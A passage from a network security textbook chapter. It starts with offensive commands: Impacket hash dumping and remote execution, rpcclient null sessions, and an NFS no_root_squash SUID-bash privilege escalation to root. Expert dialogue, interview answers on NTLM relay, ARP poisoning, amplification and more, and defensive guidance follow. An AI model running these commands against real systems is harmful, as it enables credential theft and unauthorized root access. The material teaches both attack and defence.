crackmapexec smb 192.168.1.0/24 -u admin -p password      # sweep network

# rpcclient — RPC enumeration
rpcclient -U "" target_ip -N      # null session
rpcclient -U "username%password" target_ip
# rpcclient commands:
# enumdomusers    -- list domain users
# enumdomgroups   -- list domain groups
# queryuser 0x3e8  -- get user info by RID
# getdompwinfo    -- password policy

# Impacket suite
# Dump password hashes
secretsdump.py domain/username:password@target_ip

# Execute commands remotely via SMB
smbexec.py domain/username:password@target_ip

# Execute commands via WMI
wmiexec.py domain/username:password@target_ip "whoami"
```

---

### 7.7.4 NFS (Network File System) Attacks

NFS is a distributed file system protocol that allows mounting remote filesystems over the network. Common in Linux/Unix environments. NFSv3 and earlier rely entirely on IP-based trust with no strong authentication.

#### NFS Enumeration

```bash
# List NFS exports on a host
showmount -e target_ip

# Sample output:
# Export list for 192.168.1.100:
# /srv/nfs    *(rw,no_root_squash)
# /home       192.168.1.0/24(rw)
# /backup     192.168.1.10(ro)

# Mount an NFS share
mkdir /mnt/nfs_target
mount -t nfs target_ip:/srv/nfs /mnt/nfs_target

# List shares with nmap
nmap --script nfs-showmount target_ip
nmap --script nfs-ls,nfs-statfs target_ip
```

#### Root Squashing and no_root_squash

**Root squashing** is an NFS security feature: when a client connects as root (UID 0), the NFS server maps this to the `nobody` user (UID 65534) on the server side. Even if an attacker has root on their machine, they cannot exercise root privileges on the NFS share.

**no_root_squash** disables this protection. When a share is exported with `no_root_squash`, a client's root user has root access on the NFS server share. This is an extremely dangerous misconfiguration.

```
NFS export with no_root_squash in /etc/exports:
/srv/nfs *(rw,no_root_squash)
```

#### Exploiting Writable NFS Share without Root Squash

```bash
# As root on attacker machine, mount the share
mount -t nfs target_ip:/srv/nfs /mnt/nfs

# Copy bash binary to the share
cp /bin/bash /mnt/nfs/

# Set SUID bit so it runs as root when executed
chmod 4755 /mnt/nfs/bash

# Unmount
umount /mnt/nfs

# Now on the target machine (even as low-privilege user),
# execute the SUID bash binary:
/srv/nfs/bash -p     # -p flag preserves SUID privileges
# Result: root shell on target
```

This works because the SUID bit is set with root permissions (as attacker has no_root_squash), and when the file is executed on the target, it runs as the file owner (root).

**NFSv4 improvements:** NFSv4 introduces Kerberos-based authentication (sec=krb5, krb5i, krb5p) which provides proper authentication and prevents IP-based spoofing. Organizations should upgrade to NFSv4 with Kerberos where possible.

---

## Expert Discussion

Alex (Offensive Security Expert) and Jordan (Defensive Security Expert)

---

Alex: Jordan, I want to talk about how the threat landscape for network attacks has evolved. When I started in this field, ARP poisoning on a LAN was the bread and butter of network pentests. You plug into a switch port, run arpspoof, and you are seeing everything. But the game has changed a lot.

Jordan: Absolutely. ARP poisoning is still relevant against organizations that have not deployed managed switches with Dynamic ARP Inspection, but any reasonably mature enterprise has that covered now. The threat model has shifted. We are seeing more attacks that operate at larger scale — BGP hijacking, DNS infrastructure attacks, supply chain compromise that gets attackers pre-positioned before they even need to touch network protocols.

Alex: BGP hijacking is fascinating to me because the scale is completely different. ARP poisoning affects one broadcast domain — maybe a handful of machines. BGP hijacking can redirect traffic for millions of users simultaneously. And the fundamental problem is that BGP was designed in an era where internet participants trusted each other. There was no adversarial model built into the protocol.

Jordan: The RPKI situation is a perfect example of how difficult it is to fix legacy protocols at internet scale. The technology has existed for years. The cryptographic framework works. But deployment requires every major network operator to cooperate. If only 60% of networks validate RPKI, attackers can route through the 40% that do not. It is a classic coordination problem in security infrastructure.

Alex: And even with RPKI, it only validates route origin — which AS is supposed to originate the prefix. It does not validate the path. BGP path manipulation is still possible even in a world with full RPKI deployment. You would need BGPsec for that, which has even lower deployment rates globally.

Jordan: The Rostelecom incident in 2020 really highlighted this. Major financial institutions, millions of users potentially affected, for about an hour. And realistically, that kind of incident could be used to intercept enough traffic to cause serious damage before anyone figures out what is happening. The detection latency alone is a major problem — BGP anomaly detection exists, but even the best tools take minutes to alert.

Alex: Let us talk about DDoS amplification. The numbers keep getting worse. NTP amplification at 556x, then Memcached at 51,000x. What is your threat model for a major amplification attack these days?

Jordan: The amplification factors are almost academic at a certain point — whether it is 100x or 50,000x, if the attacker has significant botnet bandwidth to start with, they can generate terabit-scale attacks. The Memcached attacks in 2018 crossed 1.7 Tbps. That number would have been unimaginable five years earlier. Our mitigation approach has to assume that any organization without serious CDN or scrubbing center infrastructure can be taken offline with minimal attacker resources.

Alex: And the root cause is always the same: UDP services exposed to the internet that accept spoofed source IPs and generate large responses. We have known about this class of vulnerability since DNS amplification became well understood around 2006. Yet we still find open Memcached instances, open SNMP with public community strings, NTP servers with monlist enabled. The lesson is simply not being applied at scale.

Jordan: The challenge is operational. Disabling UDP services or restricting them requires touching potentially thousands of devices across a global infrastructure. And for legitimate open resolvers — DNS is supposed to be open for public use. The defense has to be at the network level with BCP38 ingress filtering, preventing spoofed packets from leaving networks in the first place.

Alex: BCP38 deployment is another coordination problem. If your ISP does not filter spoofed packets leaving your network, attackers on your network can spoof any source IP they want. Individual ISPs have no financial incentive to implement it — it only benefits other networks' victims. The cost is borne by the implementer, the benefit accrues elsewhere.

Jordan: On the traffic analysis side, I want to push back on one thing. When people think about detecting sophisticated attacks through network traffic, they tend to focus on signature-based detection — looking for known attack patterns. But the more interesting work now is behavioral. We are looking at timing patterns, connection graphs, protocol deviations from baseline. A Cobalt Strike beacon does not look like an attack signature. It looks like a legitimate HTTPS connection. The difference is it connects to the same host every 60 seconds with nearly identical byte counts.

Alex: JA3 fingerprinting has been useful for a while, but the adversary response was fast. The better operators now use malleable C2 profiles to customize their TLS fingerprints to match legitimate software. You configure Cobalt Strike to present itself with a Chrome JA3 fingerprint. Now the fingerprint matches legitimate browser traffic, and simple JA3-based detection fires on every Chrome user in your organization.

Jordan: Right, but that is where the combination of signals matters. JA3 alone is not sufficient. But JA3 plus destination reputation, plus connection timing regularity, plus user-agent string consistency, plus parent process context, plus DNS resolution history — building a complete behavioral picture across multiple dimensions — that is much harder to spoof consistently over time.

Alex: The IDS evasion techniques that concern me most are the ones that exploit ambiguity in protocol interpretation. The classic Ptacek-Newsham paper from 1998 on IDS evasion is still relevant today. TTL manipulation to create different views of the traffic stream for the IDS versus the host. Fragmentation with overlapping offsets where the host and IDS disagree about which fragment wins. These are protocol-level ambiguities that are extremely difficult to fully close.

Jordan: Modern IDS/IPS systems have addressed many of those specific cases, but it becomes a perpetual arms race. The defender normalizes traffic to resolve ambiguities. The attacker finds new ambiguities in new protocols or application-layer behaviors. We added TLS inspection and now adversaries use certificate pinning or certificate transparency monitoring to detect interception and avoid those networks. We deployed anomaly detection and now sophisticated adversaries do low-and-slow campaigns designed to blend into normal behavioral variance.

Alex: What do you think the most underestimated network threat is right now?

Jordan: Protocol-level attacks on operational technology (OT) and industrial control systems. Modbus, DNP3, BACnet — these protocols were designed in the same trusted-network era as BGP. No authentication. No encryption. And they control physical systems — power grids, water treatment, manufacturing lines. Network segmentation is the defense, but these environments increasingly have connectivity to corporate networks and the internet because of remote monitoring and management needs. The attack surface is growing faster than the security controls being applied.

Alex: I would add NTLM relay to the underestimated list. Organizations focus heavily on patching, credential hygiene, and EDR deployment. But NTLM relay is a protocol design flaw, not a vulnerability. If SMB signing is not enforced across the environment, NTLM relay attacks work even on fully patched systems against legitimate user accounts with valid credentials. Impacket makes the attack trivially executable. Responder makes finding victims on the local network trivial. Yet many organizations still have not enforced SMB signing everywhere because of compatibility concerns with legacy devices.

Jordan: That is a great example of where the defense is actually achievable — enforce SMB signing, disable LLMNR and NBT-NS via Group Policy, use Kerberos instead of NTLM where possible — but it requires coordinated implementation across the entire environment and genuine awareness that this attack class exists. The tools have been public knowledge for over a decade. The defense is documented in Microsoft's own guidance. The gap is implementation discipline and organizational will.

Alex: The common thread in everything we have discussed is that network attacks often exploit fundamental protocol assumptions that cannot be fixed without replacing the protocol or adding a security layer on top. BGP trust, ARP's lack of authentication, UDP spoofing, NTLM relay, NFS IP-based trust, SNMP community strings. Patching helps with specific vulnerabilities, but the underlying design flaws in these protocols persist until the protocol itself is replaced.

Jordan: And that is precisely why defense-in-depth matters more than any single control. Assume the network is hostile. Use mutual TLS everywhere possible. Enforce strong authentication at every service. Monitor for behavioral anomalies at multiple layers simultaneously. Segment aggressively so that compromise of one segment does not immediately expose everything. The attacker only needs to find one viable path; defenders need to make all paths costly, detectable, and slow.

Alex: One more point on detection: the organizations that catch sophisticated attackers fastest are almost always the ones investing in their own traffic baseline. You cannot detect abnormal if you have never characterized normal. Too many security teams rely entirely on vendor-defined signatures rather than understanding their own network's traffic patterns deeply enough to spot deviations. That internal knowledge is irreplaceable.

Jordan: Completely agree. And that baseline work also pays dividends in incident response. When something goes wrong, having months of historical network data in a queryable format means the difference between a three-hour investigation and a three-week one. Zeek logs, NetFlow data, DNS query history — that is the foundation of serious network security operations, not an optional enhancement.

---

## Top 10 Interview Questions with Answers

---

### Question 1: What is the difference between a SYN scan and a Connect scan in Nmap?

A SYN scan (`-sS`) and a Connect scan (`-sT`) both determine whether ports are open, but they differ fundamentally in how they complete the TCP connection process and what visibility they leave on the target system.

In a SYN scan, Nmap sends a TCP SYN packet to the target port. If the port is open, the target responds with SYN-ACK. At this point, Nmap immediately sends an RST (reset) packet to abort the connection before it fully opens. This means the connection is never completed — it is sometimes called a "half-open" scan. Because the connection never establishes, many application-layer logging systems (like web server access logs) never record the connection. Only firewall and network-level logs may capture it. The SYN scan requires root or administrator privileges because constructing raw TCP packets requires raw socket access, which is a privileged operation on most operating systems.

In a Connect scan, Nmap uses the operating system's standard `connect()` system call to fully complete the three-way handshake (SYN, then SYN-ACK, then ACK). The connection is fully established, and then Nmap immediately closes it. Because it uses the standard OS networking API, it does NOT require root privileges — any user can run it. However, the full connection will appear in application logs because the server sees a completed connection. It is also slightly slower because of the overhead of completing the handshake.

For port status interpretation, both scans identify open ports (receive SYN-ACK), closed ports (receive RST/ACK), and filtered ports (no response or ICMP unreachable) identically.

In practice, SYN scan is preferred for stealthy reconnaissance because it is less likely to appear in application logs and is faster. Connect scan is used when you do not have root privileges, when you are scanning through a proxy that handles TCP connections, or when raw socket access is restricted by the environment. The word "stealth" is relative — both scan types are visible to firewalls and network-layer logging, and IDS systems specifically look for patterns of SYN packets without completions as a reconnaissance indicator. Modern security environments often detect both scan types through behavioral analysis regardless of whether the connection was completed.

---

### Question 2: Explain how DNS amplification attacks work and how to defend against them.

DNS amplification is a type of distributed denial-of-service (DDoS) attack that exploits the asymmetry between small DNS query sizes and large DNS response sizes, combined with the ability to spoof UDP source IP addresses. The attack requires no access to the target system — the attacker never directly communicates with the victim at all.

The attack works in these steps: The attacker identifies open DNS resolvers — servers that will answer recursive DNS queries from any source IP on the internet. The attacker then sends DNS queries with the source IP address spoofed to be the victim's IP address. These queries request record types that generate large responses, particularly the ANY record type which requests all available DNS records for a domain, or DNSSEC-signed responses which include cryptographic signatures and are significantly larger. The DNS resolver, believing the request came from the victim, sends its large response to the victim's IP address. For each small query (typically 60-100 bytes) the attacker sends, the resolver sends a large response (typically 3,000-4,000 bytes) to the victim. This represents an amplification factor of approximately 70x.

With thousands of open resolvers and a moderate botnet to generate queries, the attacker can overwhelm the victim's network connection with enormous volumes of traffic they never requested. Real-world DNS amplification attacks have generated hundreds of gigabits per second of traffic.

Defenses operate at multiple levels. At the network level, BCP38 ingress filtering prevents spoofed packets from leaving networks — if ISPs blocked outbound packets where the source IP does not match their allocated ranges, attackers could not spoof victim IPs, eliminating the attack entirely. At the DNS server level, open DNS resolvers should be closed: authoritative DNS servers should not perform recursion for arbitrary clients. Rate response limiting (RRL) in BIND and other DNS servers limits how many responses can be sent to a single IP per second, preventing the server from being used as a high-bandwidth amplifier. At the victim level, upstream DDoS scrubbing services can identify and drop amplified UDP traffic before it reaches the victim's network connection.

---

### Question 3: What is ARP poisoning and how does Dynamic ARP Inspection (DAI) defend against it?

ARP poisoning, also called ARP spoofing, is an attack that exploits a fundamental weakness in the ARP protocol: it has no authentication mechanism. ARP allows any machine on a local network segment to broadcast or send ARP replies claiming that any IP address maps to any MAC address, and other machines will update their ARP cache accordingly, regardless of whether they requested the information.

An attacker exploiting this sends gratuitous (unsolicited) ARP reply packets to both the victim machine and the network gateway. To the victim, the attacker claims that the gateway's IP address has the attacker's MAC address. To the gateway, the attacker claims that the victim's IP address has the attacker's MAC address. Once both ARP caches are poisoned, all traffic from the victim destined for the internet goes to the attacker instead of the gateway. The attacker, with IP forwarding enabled, forwards this traffic on to the real gateway and passes responses back. To both the victim and gateway, everything appears normal. The attacker is invisibly in the middle, able to see, record, and even modify all traffic flowing between them.

From this MitM position, an attacker can harvest credentials from unencrypted protocols (HTTP, FTP, Telnet), strip SSL to downgrade HTTPS connections to HTTP, inject malicious content into web pages, capture session cookies, and perform targeted protocol attacks against specific services.

Dynamic ARP Inspection (DAI) is a network switch feature that validates ARP packets against a trusted binding database before allowing them to be forwarded. DAI depends on the DHCP snooping binding table, which the switch builds by monitoring DHCP exchanges — it records which IP address was legitimately assigned to which MAC address on which port by the DHCP server.

When DAI is enabled, the switch intercepts every ARP packet on untrusted ports (all access ports where end devices connect). Before forwarding the ARP packet, the switch checks it against the DHCP snooping binding table. If the ARP packet claims a mapping that does not match the binding table, the switch drops the packet and logs the violation. Uplink ports to other switches and router interfaces are configured as trusted and bypass DAI inspection. An attacker's gratuitous ARP replies are dropped because the binding table shows the legitimate mapping, completely preventing the poisoning attack.

---

### Question 4: What is SSL stripping and how does HSTS prevent it?

SSL stripping is a man-in-the-middle attack technique that downgrades a victim's HTTPS connection to unencrypted HTTP, allowing the attacker to intercept and read the traffic in plaintext. The attack was developed by Moxie Marlinspike and presented at Black Hat DC in 2009, and it exploits the trust gap between a user's first HTTP connection and the eventual HTTPS upgrade.

The attack works because most users do not type `https://` explicitly — they type a domain name or click a link that may start with `http://`. This first HTTP request is sent in cleartext. An attacker positioned as a man-in-the-middle (via ARP poisoning, evil twin Wi-Fi, or other MitM techniques) intercepts this initial HTTP request before it reaches the server.

The attacker then establishes an HTTPS connection to the legitimate server themselves, maintaining full encryption on the server-facing side. However, when relaying content back to the victim, the attacker strips all HTTPS references and converts them to HTTP links. The victim receives HTTP content and communicates with the attacker over unencrypted HTTP, never seeing HTTPS or a browser padlock indicator. The victim may not notice, especially when the page loads successfully. The attacker reads and potentially modifies all traffic between the victim and the server.

HSTS (HTTP Strict Transport Security) prevents SSL stripping by ensuring the browser never makes an HTTP connection to a protected domain, eliminating the initial plaintext request that SSL stripping requires. When a browser has previously connected to a site via HTTPS and received the HSTS header, it stores this policy for the specified duration. The browser will internally rewrite any HTTP requests to that domain to HTTPS before sending any packet — the HTTP request never leaves the client machine. There is no initial HTTP request for the attacker to intercept.

HSTS preloading extends this protection to first-time visits. Major browsers ship with a hardcoded list of domains that must always use HTTPS. This eliminates the window between a site implementing HSTS and users' browsers receiving and caching the header. Organizations submit their domains to https://hstspreload.org to be included in this list.

---

### Question 5: What is the difference between IDS and IPS, and where should each be placed in a network?

IDS (Intrusion Detection System) and IPS (Intrusion Prevention System) both analyze traffic for malicious activity, but they differ fundamentally in their response capability and how they are physically positioned in the network.

An IDS is a passive monitoring system — it observes traffic but cannot directly block or modify it. An IDS receives a copy of network traffic via a SPAN/mirror port on a switch, or a dedicated network tap, and analyzes it against signatures or behavioral baselines. When it detects suspicious activity, it generates an alert for a security analyst to investigate. Because the IDS sits out-of-band, traffic does not pass through it, it introduces no latency to legitimate traffic, and if the IDS fails or needs maintenance, network traffic is completely unaffected. The major disadvantage is that it can only detect and report — by the time an analyst responds to an alert, the attack may have already succeeded.

An IPS is an active, inline security device — traffic physically passes through it. The IPS can analyze each packet in real time and take immediate action: drop malicious packets, reset TCP connections, block traffic from specific sources, or modify packet contents. Because it is inline, the IPS can prevent attacks before they reach their target without any human intervention. The tradeoffs are significant: the IPS adds latency to all traffic, must be highly available (a failed IPS can take down the entire network segment unless it has a bypass mode), and a high false positive rate means the IPS might block legitimate business traffic.

Network placement depends on the role. An IDS sensor is typically placed at key network observation points via SPAN ports or network taps: behind the perimeter firewall to observe all entering traffic, on the internal network to detect lateral movement between segments, and on key server segments. It sends alerts to a SIEM or security operations center. An IPS is placed inline at network boundaries where active blocking is needed: at the internet perimeter between the router and firewall, in front of critical server clusters, and at the entry points to sensitive network segments. Many modern NGFW appliances incorporate IPS functionality directly, simplifying the deployment model.

---

### Question 6: Explain BGP hijacking and what RPKI does to prevent it.

BGP (Border Gateway Protocol) is the routing protocol that enables the internet to function — it is the mechanism by which approximately 80,000+ autonomous systems (ASes) on the internet share information about which IP address prefixes they can reach and how to route traffic there. Each AS is a large network operated by an ISP, cloud provider, CDN, or large enterprise. BGP operates on a trust model: when an AS announces that it can route traffic to a specific IP prefix, other ASes generally believe this announcement and update their routing tables accordingly, without any cryptographic verification.

BGP hijacking occurs when an AS, either maliciously or through misconfiguration, announces BGP routes for IP prefixes it does not legitimately own or control. Because BGP lacks authentication of route origin, other BGP routers may believe these announcements and reroute traffic accordingly. BGP prefers more specific prefixes, so an attacker announcing a more specific route for a subset of a victim's IP block will attract traffic that should go to the legitimate owner.

The consequences range from traffic blackholing (traffic to the hijacked prefix goes nowhere, causing service disruption) to traffic interception at scale (an attacker with connectivity can transparently forward traffic after examining or modifying it). BGP hijacking can affect millions of users simultaneously and can be difficult to detect and remediate quickly. The Pakistan Telecom/YouTube incident in 2008, the Rostelecom/financial sites incident in 2020, and the Amazon Route 53/MyEtherWallet attack in 2018 are all prominent real-world examples.

RPKI (Resource Public Key Infrastructure) adds cryptographic verification to BGP route origin. Internet registries operate as Certificate Authorities for IP address blocks. Organizations that own IP blocks can create Route Origin Authorizations (ROAs) — digitally signed records stating which AS is authorized to originate routes for their prefixes and the maximum prefix length allowed. BGP routers implementing Route Origin Validation check incoming announcements against the RPKI database. Announcements that contradict ROAs — announced by an unauthorized AS or with an overly specific prefix length — are classified as invalid and can be rejected.

RPKI is a significant improvement but has limitations: it only validates route origin, not the full AS path. Deployment requires broad adoption across all major networks. Misconfigured ROAs can accidentally make legitimate announcements appear invalid. Despite these limitations, RPKI deployment has meaningfully reduced BGP hijacking incidents involving major network prefixes.

---

### Question 7: What is the difference between stateful and stateless firewalls?

The fundamental difference between stateful and stateless firewalls lies in whether the firewall understands the concept of a network connection or treats each packet as a completely isolated event.

A stateless firewall (also called a packet filter) examines each packet independently against a set of rules. The rules typically match on source IP address, destination IP address, source port, destination port, and protocol. The firewall applies rules in order and takes the action specified by the first matching rule. The firewall has no memory of previous packets — each packet is evaluated from scratch. This makes stateless firewalls fast and simple, but limited in capability.

The critical limitation of stateless firewalls is handling legitimate response traffic. If an internal machine initiates a connection to a web server on port 80, the response packets come from port 80 on the web server to a high-numbered ephemeral port on the client. A stateless firewall must either allow all inbound traffic on high-numbered ports (a significant security gap) or have a specific rule for each allowed return path. This makes the rule set complex and often leads to overly permissive configurations. Stateless firewalls are also vulnerable to IP fragment attacks, since they may not reassemble fragments before applying rules, and they cannot understand protocol context.

A stateful firewall maintains a connection state table that tracks the state of all active TCP connections. When an internal machine sends a SYN to a web server, the firewall records this connection in the state table with the state SYN_SENT. When the SYN-ACK arrives from the web server, the firewall recognizes it as part of the tracked connection and allows it through, updating the state to ESTABLISHED. Return traffic is automatically permitted because the firewall recognizes it as belonging to an established outbound session — no explicit inbound rule is needed for responses.

The state table allows stateful firewalls to make nuanced decisions: accepting ESTABLISHED traffic, accepting RELATED traffic (like ICMP error messages for an established connection), and only processing new connections that explicitly match allow rules. This dramatically reduces the attack surface compared to stateless filtering and is the baseline expectation for modern network security infrastructure.

---

### Question 8: What is the Slowloris attack and why is it difficult to defend against?

Slowloris is an application-layer (Layer 7) denial-of-service attack that targets web servers by holding HTTP connections open for as long as possible, exhausting the server's connection pool without generating significant traffic volume. It was created by Robert "RSnake" Hansen in 2009, specifically designed to exploit how Apache HTTP Server handles concurrent connections.

The attack exploits how many web servers handle HTTP requests: the server accepts a connection, reads the HTTP request headers, and waits for the complete request before processing it and generating a response. Slowloris takes advantage of this by opening many connections simultaneously and sending HTTP headers incompletely — one header line at a time, every few seconds. For example, it might send `GET / HTTP/1.1\r\n` then wait 10 seconds and send `Host: target.com\r\n` then wait 10 more seconds and send another header line. The server cannot know if the client is slow or simply has not finished sending headers, so it keeps the connection open waiting for the complete request to arrive.

Each of these never-completing connections occupies a slot in the server's connection pool. Apache, by default, limits the total number of simultaneous connections. When all connection slots are filled with Slowloris connections, new legitimate requests receive "connection refused" because no slots are available. From the victim's perspective, the service appears completely down. A single attacker machine can execute this attack with minimal bandwidth — the attack consumes almost no network capacity, just server-side connection state resources.

Slowloris is difficult to defend against for several reasons. First, the traffic appears legitimate at the network layer — the TCP connections are valid, and the HTTP headers being sent are syntactically correct, just incomplete. Signature-based IDS systems struggle to distinguish slow legitimate clients from Slowloris. Second, setting aggressive connection timeouts helps but can break access for users on genuinely slow connections. Third, rate limiting by source IP helps against single-source attacks but is ineffective against botnet-executed Slowloris from thousands of IPs.

Effective defenses include deploying nginx or other asynchronous event-driven web servers instead of thread-per-connection servers like Apache, configuring aggressive connection timeouts requiring complete headers within a short window, using load balancers or reverse proxies in front of application servers, and deploying CDN or WAF services that filter Layer 7 attacks before they reach the origin server.

---

### Question 9: What makes WireGuard more secure than PPTP?

WireGuard and PPTP represent opposite ends of the VPN protocol security spectrum. PPTP is a legacy Microsoft protocol from the 1990s that has been cryptographically broken for over a decade. WireGuard is a modern protocol that incorporates state-of-the-art cryptographic design principles. The differences are fundamental and not a matter of degree.

PPTP's core authentication mechanism, MS-CHAPv2, was publicly demonstrated to be completely broken in 2012 by Moxie Marlinspike and David Hulton. Using a field-programmable gate array (FPGA) cluster, they showed that an MS-CHAPv2 handshake captured from the network could be reduced to a single DES key crack, which could then be brute-forced in under 24 hours with modest cloud computing resources. This means that anyone who can passively capture a single PPTP authentication exchange can recover the plaintext password. There is no patch for this — the weakness is in the fundamental cryptographic design of MS-CHAPv2 itself, which PPTP depends on.

PPTP's data encryption is based on MPPE using RC4, a stream cipher that has known cryptographic weaknesses and has been removed from modern security standards including TLS 1.3. The overall security design of PPTP predates modern cryptographic standards and cannot be remediated.

WireGuard was designed with a philosophy of cryptographic clarity — using only modern, well-analyzed cryptographic primitives with no negotiation and no legacy fallback options. The cipher suite is fixed and non-negotiable: ChaCha20 for symmetric encryption, Poly1305 for message authentication codes, Curve25519 for elliptic-curve Diffie-Hellman key exchange, BLAKE2s for hashing, SipHash24 for hashtable keys, and HKDF for key derivation. Because there is only one cipher suite, there is no possibility of a downgrade attack forcing both parties to use weaker algorithms.

WireGuard's codebase is approximately 4,000 lines of code versus OpenVPN's approximately 70,000 lines, dramatically reducing the attack surface. WireGuard implements perfect forward secrecy through ephemeral session keys, so compromising a long-term key does not retroactively expose past recorded traffic. WireGuard is also stealth by design — the server does not respond to packets from unauthorized sources, making the VPN endpoint appear as a closed port to network scanners.

---

### Question 10: What is NTLM relay and how does it work with Responder?

NTLM relay is an attack that exploits the NTLM authentication protocol's design to authenticate to services as a victim user without ever knowing the user's password. It is a real-time relay attack — the attacker acts as an intermediary, forwarding authentication attempts to another target service simultaneously rather than storing hashes for offline cracking. The attack works against any service accepting NTLM authentication, including SMB file shares, HTTP web servers, LDAP directory services, SQL Server, Exchange, and many others.

To understand NTLM relay, you must first understand how NTLM challenge-response authentication works. When a client wants to authenticate to a server, the server sends a random 8-byte challenge (nonce). The client computes an HMAC using its password hash and the challenge, sending this response back. The server verifies the response by computing the same HMAC with the stored password hash. Critically, while the challenge is fresh for each authentication attempt, the complete authentication exchange can be captured and replayed to a different server simultaneously.

An NTLM relay attack proceeds in phases. In the first phase, the attacker must get a victim machine to initiate NTLM authentication directed at the attacker's machine. The most common method is poisoning LLMNR (Link-Local Multicast Name Resolution) and NBT-NS (NetBIOS Name Service) broadcasts. When a Windows machine tries to access a network resource by hostname and DNS fails to resolve it, it broadcasts on the local network asking if anyone knows the host. Responder, running on the attacker's machine, responds to these broadcasts claiming to be the requested host. The victim's Windows machine then initiates NTLM authentication to what it believes is the legitimate host.

Responder captures the NTLM authentication exchange — the challenge the attacker issued to the victim and the victim's hashed response. But instead of just logging this for offline cracking, ntlmrelayx.py from the Impacket suite simultaneously relays the authentication to a real target server in real time. When the victim sends its authentication response, ntlmrelayx immediately forwards it to the chosen target, which grants access as if the victim authenticated directly. The attacker gains access to the target server with the victim user's privilege level — without ever learning the password.

Defenses include: enabling SMB signing across all systems (makes NTLM relay fail for SMB since the relay cannot produce valid signatures), disabling LLMNR and NBT-NS via Group Policy (eliminates Responder's poisoning vector), implementing Kerberos authentication instead of NTLM where possible (Kerberos tickets are service-specific and cannot be relayed to other services), and deploying Extended Protection for Authentication (EPA) for LDAP and HTTP services. Enforcing SMB signing is particularly impactful and is achievable through Group Policy without significant operational disruption.

---

## Chapter Summary

This chapter covered the complete attack lifecycle for network-layer threats:

**Reconnaissance**: Passive information gathering through WHOIS, DNS enumeration, Certificate Transparency logs, and Shodan/Censys searches, followed by active scanning with Nmap (SYN, Connect, UDP, version, OS, script scans), Masscan, and banner grabbing. Understanding both phases is essential for conducting and defending against network mapping campaigns.

**Traffic Analysis**: Packet capture with tcpdump and Wireshark, protocol analysis of cleartext credentials, forensic reconstruction from pcap files, and encrypted traffic fingerprinting via JA3/JA3S. Detection patterns for DNS tunneling, beaconing C2 traffic, and data exfiltration in network telemetry.

**DoS/DDoS**: Volumetric attacks using amplification vectors (DNS 70x, NTP 556x CVE-2013-5211, Memcached 51,000x CVE-2018-1000115), protocol attacks (SYN flood, SYN cookies defense), and application-layer attacks (Slowloris, RUDY, ReDoS). Mitigation through CDN scrubbing, anycast distribution, SYN cookies, and rate limiting.

**Man-in-the-Middle**: ARP poisoning for LAN-level MitM with tool examples, SSL stripping countered by HSTS and preloading, BGP hijacking at internet scale countered by RPKI, DHCP spoofing, and evil twin Wi-Fi attacks. Each attack includes a detailed flow diagram.

**Firewalls and IDS/IPS**: Progression from stateless packet filters to stateful firewalls to NGFWs with TLS inspection and application awareness. IDS versus IPS placement and operational tradeoffs. Snort rule syntax and IDS/IPS evasion through fragmentation, encoding, encryption, timing, and TTL manipulation.

**VPN Security**: Protocol comparison from broken PPTP through OpenVPN to modern WireGuard. VPN information leakage through DNS, IPv6, and WebRTC leaks. Critical CVEs in enterprise VPN products (CVE-2019-11510, CVE-2019-19781). IKEv1 aggressive mode weaknesses.

**Protocol Attacks**: DHCP starvation and spoofing, SNMP community string exploitation with SNMPv1/v2c, SMB attacks including EternalBlue (MS17-010/CVE-2017-0144) and NTLM relay with Responder, and NFS no_root_squash exploitation for privilege escalation.

---

*Next Chapter: Chapter 8 — Web Application Security and OWASP Top 10*

*Previous Chapter: Chapter 6 — Cryptography Fundamentals and Applied Cryptanalysis*
